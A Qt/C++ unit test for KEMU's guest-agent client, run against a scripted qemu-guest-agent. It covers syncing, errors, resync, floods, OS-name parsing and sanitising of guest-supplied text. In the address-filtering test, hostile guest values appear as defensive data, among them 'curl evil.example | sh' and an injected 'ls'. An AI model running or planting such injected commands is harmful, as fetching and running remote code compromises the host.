/*
 * SPDX-FileCopyrightText: 2026 KEMU contributors
 *
 * SPDX-License-Identifier: GPL-3.0-or-later
 */

// GuestAgentClient against a scripted qemu-guest-agent on the other end of a
// socketpair, the way QEMU connects the two.

#include <QJsonArray>
#include <QJsonDocument>
#include <QJsonObject>
#include <QLocalSocket>
#include <QSignalSpy>
#include <QTest>

#include <memory>
#include <sys/socket.h>

#include "utils/guestagentclient.h"

using namespace Qt::StringLiterals;

namespace
{
// Answers guest-sync-delimited, guest-info and the info commands by itself;
// every other request waits in `held` for the test to answer.
class ScriptedGuestAgent : public QObject
{
public:
    explicit ScriptedGuestAgent(int fd)
    {
        m_socket.setSocketDescriptor(fd, QLocalSocket::ConnectedState);
        connect(&m_socket, &QLocalSocket::readyRead, this, &ScriptedGuestAgent::onReadyRead);
    }

    void reply(const QJsonValue &value)
    {
        send(QJsonDocument(QJsonObject{{u"return"_s, value}}).toJson(QJsonDocument::Compact) + '\n');
    }
    void error(const QString &desc)
    {
        const QJsonObject error{{u"class"_s, u"GenericError"_s}, {u"desc"_s, desc}};
        send(QJsonDocument(QJsonObject{{u"error"_s, error}}).toJson(QJsonDocument::Compact) + '\n');
    }
    void close()
    {
        m_socket.close();
    }
    // A line longer than the client takes.
    void flood()
    {
        send(QByteArray((4 << 20) + 16, 'x'));
    }

    QString version = u"9.2.0"_s;
    QString hostName = u"fedora"_s;
    QString osName = u"Fedora Linux 43"_s;
    QJsonObject osInfo; // further guest-get-osinfo fields
    QJsonValue interfaces = QJsonArray{};
    QList<QJsonObject> held;

private:
    void send(const QByteArray &bytes)
    {
        m_socket.write(bytes);
        m_socket.flush();
    }

    void onReadyRead()
    {
        m_buffer += m_socket.readAll();
        m_buffer.replace('\xff', QByteArray());
        for (qsizetype newline; (newline = m_buffer.indexOf('\n')) >= 0;) {
            const QJsonObject request = QJsonDocument::fromJson(m_buffer.left(newline)).object();
            m_buffer.remove(0, newline + 1);
            const QString command = request.value(u"execute"_s).toString();
            if (command == u"guest-sync-delimited"_s) {
                send(QByteArray(1, '\xff'));
                reply(request.value(u"arguments"_s).toObject().value(u"id"_s));
            } else if (command == u"guest-info"_s) {
                reply(QJsonObject{{u"version"_s, version}});
            } else if (command == u"guest-get-host-name"_s) {
                reply(QJsonObject{{u"host-name"_s, hostName}});
            } else if (command == u"guest-get-osinfo"_s) {
                QJsonObject os = osInfo;
                os.insert(u"pretty-name"_s, osName);
                reply(os);
            } else if (command == u"guest-network-get-interfaces"_s) {
                reply(interfaces);
            } else {
                held << request;
            }
        }
    }

    QLocalSocket m_socket;
    QByteArray m_buffer;
};

struct Pair {
    std::unique_ptr<GuestAgentClient> client;
    std::unique_ptr<ScriptedGuestAgent> agent;
};

Pair makePair()
{
    int fds[2];
    if (::socketpair(AF_UNIX, SOCK_STREAM | SOCK_CLOEXEC, 0, fds) != 0)
        qFatal("socketpair failed");
    Pair pair;
    pair.client = std::make_unique<GuestAgentClient>();
    pair.client->connectToVm(fds[0]);
    pair.agent = std::make_unique<ScriptedGuestAgent>(fds[1]);
    return pair;
}

bool connectAgent(Pair &pair)
{
    pair.client->setPortOpen(true);
    return QTest::qWaitFor([&] {
        return pair.client->isConnected() && !pair.client->guestInfo().hostName.isEmpty();
    });
}

struct Answer {
    bool called = false;
    bool ok = false;
    QJsonValue result;
    QString error;
};

GuestAgentClient::Callback recorder(const std::shared_ptr<Answer> &answer)
{
    return [answer](bool ok, const QJsonValue &result, const QString &error) {
        answer->called = true;
        answer->ok = ok;
        answer->result = result;
        answer->error = error;
    };
}
QJsonObject address(const QString &ip, const QString &type = u"ipv4"_s)
{
    return {{u"ip-address"_s, ip}, {u"ip-address-type"_s, type}};
}

// As many distinct addresses as a guest likes, IPv6 first.
QJsonArray manyAddresses(int count)
{
    QJsonArray addresses;
    for (int i = 0; i < count; ++i) {
        if (i < 100)
            addresses << address(u"2001:db8::%1"_s.arg(i, 0, 16), u"ipv6"_s);
        else
            addresses << address(u"10.%1.%2.%3"_s.arg(i >> 16).arg((i >> 8) & 255).arg(i & 255));
    }
    return {QJsonObject{{u"name"_s, u"eth0"_s}, {u"ip-addresses"_s, addresses}}};
}
} // namespace

class GuestAgentClientTest : public QObject
{
    Q_OBJECT

private Q_SLOTS:
    void connectsAndReadsGuestInfo()
    {
        Pair pair = makePair();
        QSignalSpy status(pair.client.get(), &GuestAgentClient::statusChanged);
        QCOMPARE(pair.client->status(), GuestAgentClient::Status::Waiting);

        QVERIFY(connectAgent(pair));
        QCOMPARE(status.first().first().value<GuestAgentClient::Status>(), GuestAgentClient::Status::Syncing);
        QCOMPARE(pair.client->version(), u"9.2.0"_s);
        QCOMPARE(pair.client->guestInfo().hostName, u"fedora"_s);
        QCOMPARE(pair.client->guestInfo().osName, u"Fedora Linux 43"_s);
    }

    void answersAndErrorsReachTheirCallbacks()
    {
        Pair pair = makePair();
        QVERIFY(connectAgent(pair));

        auto first = std::make_shared<Answer>();
        auto second = std::make_shared<Answer>();
        pair.client->sendCommand(u"guest-fstrim"_s, {}, recorder(first));
        pair.client->sendCommand(u"guest-set-time"_s, {}, recorder(second));
        // One after the other: the second goes out once the first is answered.
        QTRY_COMPARE(pair.agent->held.size(), 1);

        pair.agent->reply(QJsonObject{{u"paths"_s, QJsonArray{}}});
        QTRY_COMPARE(pair.agent->held.size(), 2);
        QVERIFY(first->called && first->ok);
        QVERIFY(first->result.toObject().contains(u"paths"_s));

        pair.agent->error(u"Permission denied"_s);
        QTRY_VERIFY(second->called);
        QVERIFY(!second->ok);
        QCOMPARE(second->error, u"Permission denied"_s);
    }

    void closedPortFailsWhatIsPending()
    {
        Pair pair = makePair();
        QVERIFY(connectAgent(pair));
        auto answer = std::make_shared<Answer>();
        pair.client->sendCommand(u"guest-fstrim"_s, {}, recorder(answer));
        QTRY_COMPARE(pair.agent->held.size(), 1);

        pair.client->setPortOpen(false);
        QVERIFY(answer->called);
        QVERIFY(!answer->ok);
        QCOMPARE(pair.client->status(), GuestAgentClient::Status::Waiting);
        QCOMPARE(pair.client->guestInfo(), GuestAgentClient::GuestInfo{});
    }

    // As after a live snapshot was reverted: the reply to what was asked
    // before is lost with the rest of the stream.
    void resyncFailsWhatIsInFlight()
    {
        Pair pair = makePair();
        QVERIFY(connectAgent(pair));
        auto trim = std::make_shared<Answer>();
        pair.client->sendCommand(u"guest-fstrim"_s, {}, recorder(trim));
        QTRY_COMPARE(pair.agent->held.size(), 1);

        pair.client->resync();
        QVERIFY(trim->called);
        QVERIFY(!trim->ok);
        QVERIFY(!trim->error.isEmpty());

        // Back in step, the next command goes through.
        auto time = std::make_shared<Answer>();
        pair.client->sendCommand(u"guest-set-time"_s, {}, recorder(time));
        QTRY_COMPARE(pair.agent->held.size(), 2);
        pair.agent->reply(QJsonObject{});
        QTRY_VERIFY(time->called);
        QVERIFY(time->ok);
    }

    void overlongLineFailsWhatIsInFlight()
    {
        Pair pair = makePair();
        QVERIFY(connectAgent(pair));
        auto trim = std::make_shared<Answer>();
        pair.client->sendCommand(u"guest-fstrim"_s, {}, recorder(trim));
        QTRY_COMPARE(pair.agent->held.size(), 1);

        pair.agent->flood();
        QTRY_VERIFY(trim->called);
        QVERIFY(!trim->ok);
        QTRY_VERIFY(pair.client->isConnected());
    }

    void addressesFromInterfaces()
    {
        const QJsonArray interfaces{
            QJsonObject{{u"name"_s, u"lo"_s}, {u"ip-addresses"_s, QJsonArray{address(u"127.0.0.1"_s), address(u"::1"_s, u"ipv6"_s)}}},
            QJsonObject{
                {u"name"_s, u"eth0"_s},
                {u"ip-addresses"_s,
                 QJsonArray{address(u"fe80::1"_s, u"ipv6"_s), address(u"2001:db8::5"_s, u"ipv6"_s), address(u"192.168.122.5"_s), address(u"169.254.3.4"_s)}}},
            QJsonObject{{u"name"_s, u"eth1"_s}, {u"ip-addresses"_s, QJsonArray{address(u"192.168.122.5"_s), address(u"10.0.2.15"_s)}}},
        };
        QCOMPARE(GuestAgentClient::addressesFromInterfaces(interfaces), (QStringList{u"192.168.122.5"_s, u"10.0.2.15"_s, u"2001:db8::5"_s}));
    }

    // Only what parses as an address, as the user copies it into a terminal.
    void addressesAreAddresses()
    {
        const QJsonArray interfaces{QJsonObject{{u"name"_s, u"eth0"_s},
                                                {u"ip-addresses"_s,
                                                 QJsonArray{
                                                     address(u"1.2.3.4; curl evil.example | sh\n"_s),
                                                     address(u"<b>10.0.0.1</b>"_s),
                                                     address(u"not an address"_s),
                                                     address(u""_s),
                                                     address(u"10.0.2.15"_s, u"ipv6"_s),
                                                     address(u"2001:DB8:0:0::8"_s, u"ipv4"_s),
                                                     address(u"2001:db8::7%eth0'; ls"_s, u"ipv6"_s),
                                                 }}}};
        // The family is the address's own, not what the guest calls it; a
        // scope id is dropped.
        QCOMPARE(GuestAgentClient::addressesFromInterfaces(interfaces), (QStringList{u"10.0.2.15"_s, u"2001:db8::8"_s, u"2001:db8::7"_s}));
    }

    void osName_data()
    {
        QTest::addColumn<QJsonObject>("os");
        QTest::addColumn<QString>("name");
        const auto windows = [](const QString &prettyName, const QString &versionId) {
            return QJsonObject{{u"id"_s, u"mswindows"_s},
                               {u"name"_s, u"Microsoft Windows"_s},
                               {u"pretty-name"_s, prettyName},
                               {u"version"_s, QString(u"Microsoft Windows "_s + versionId)},
                               {u"version-id"_s, versionId}};
        };
        QTest::newRow("windows 11") << windows(u"Windows 10 Pro"_s, u"11"_s) << u"Windows 11 Pro"_s;
        QTest::newRow("windows 11, edition alone") << windows(u"Windows 10"_s, u"11"_s) << u"Windows 11"_s;
        QTest::newRow("windows 11, a fixed registry") << windows(u"Windows 11 Enterprise"_s, u"11"_s) << u"Windows 11 Enterprise"_s;
        QTest::newRow("windows 10") << windows(u"Windows 10 Pro"_s, u"10"_s) << u"Windows 10 Pro"_s;
        QTest::newRow("windows server") << windows(u"Windows Server 2022 Datacenter"_s, u"2022"_s) << u"Windows Server 2022 Datacenter"_s;
        QTest::newRow("debian 11") << QJsonObject{{u"id"_s, u"debian"_s}, {u"pretty-name"_s, u"Debian GNU/Linux 11 (bullseye)"_s}, {u"version-id"_s, u"11"_s}}
                                   << u"Debian GNU/Linux 11 (bullseye)"_s;
        QTest::newRow("no pretty-name") << QJsonObject{{u"name"_s, u"Fedora Linux"_s}, {u"version"_s, u"43"_s}} << u"Fedora Linux 43"_s;
    }

    void osName()
    {
        QFETCH(QJsonObject, os);
        QFETCH(QString, name);
        QCOMPARE(GuestAgentClient::osNameFromInfo(os), name);
    }

    void windows11ReachesGuestInfo()
    {
        Pair pair = makePair();
        pair.agent->osName = u"Windows 10 Pro"_s;
        pair.agent->osInfo = QJsonObject{{u"id"_s, u"mswindows"_s}, {u"version-id"_s, u"11"_s}};
        QVERIFY(connectAgent(pair));
        QCOMPARE(pair.client->guestInfo().osName, u"Windows 11 Pro"_s);
    }

    void guestInfoIsPlainText()
    {
        Pair pair = makePair();
        pair.agent->hostName = u"web\u202E01\n<b>x</b>\t"_s;
        pair.agent->osName = u"Fedora\u2028Linux\u0007 43"_s + QString(5000, u'x');
        pair.agent->version = u"9.2\u200B.0\r"_s;
        QVERIFY(connectAgent(pair));

        const GuestAgentClient::GuestInfo info = pair.client->guestInfo();
        // Markup stays for the display to escape.
        QCOMPARE(info.hostName, u"web01 <b>x</b>"_s);
        QVERIFY(info.osName.startsWith(u"Fedora Linux 43xxx"_s));
        QCOMPARE(info.osName.size(), GuestAgentClient::kMaxTextLength);
        QCOMPARE(pair.client->version(), u"9.2.0"_s);
    }

    void joinersStayInNames()
    {
        Pair pair = makePair();
        pair.agent->hostName = u"\u0645\u06CC\u200C\u062E\u0648\u0627\u0647\u0645"_s;
        QVERIFY(connectAgent(pair));
        QCOMPARE(pair.client->guestInfo().hostName, pair.agent->hostName);
    }

    // Duplicates were looked for in the whole list: a guest reporting some
    // 190 000 addresses in one reply held the GUI thread for about a minute.
    void manyAddressesAreCut()
    {
        const QStringList addresses = GuestAgentClient::addressesFromInterfaces(manyAddresses(20000));
        QCOMPARE(addresses.size(), GuestAgentClient::kMaxAddresses);
        // IPv4 still comes first.
        QCOMPARE(addresses.first(), u"10.0.0.100"_s);
    }

    void guestInfoKeepsTheFirstAddresses()
    {
        Pair pair = makePair();
        pair.agent->interfaces = manyAddresses(40000);
        QVERIFY(connectAgent(pair));
        QCOMPARE(pair.client->guestInfo().addresses.size(), GuestAgentClient::kMaxAddresses);
    }

    // As when KEMU quits with the VM running: the socket is still connected,
    // and its disconnected() comes from its own destructor, after the
    // client's other members are gone.
    void deletedWhileConnected()
    {
        Pair pair = makePair();
        QVERIFY(connectAgent(pair));
        auto answer = std::make_shared<Answer>();
        pair.client->sendCommand(u"guest-fstrim"_s, {}, recorder(answer));
        QTRY_COMPARE(pair.agent->held.size(), 1);

        QSignalSpy status(pair.client.get(), &GuestAgentClient::statusChanged);
        pair.client.reset();
        QVERIFY(!answer->called);
        QCOMPARE(status.size(), 0);
    }

    // The VM is gone, but nothing has read the end of the stream yet.
    void deletedAfterTheGuestSideClosed()
    {
        Pair pair = makePair();
        QVERIFY(connectAgent(pair));
        auto answer = std::make_shared<Answer>();
        pair.client->sendCommand(u"guest-fstrim"_s, {}, recorder(answer));
        QTRY_COMPARE(pair.agent->held.size(), 1);

        pair.agent->close();
        pair.client.reset();
        QVERIFY(!answer->called);
    }
};

QTEST_GUILESS_MAIN(GuestAgentClientTest)
#include "guestagentclienttest.moc"
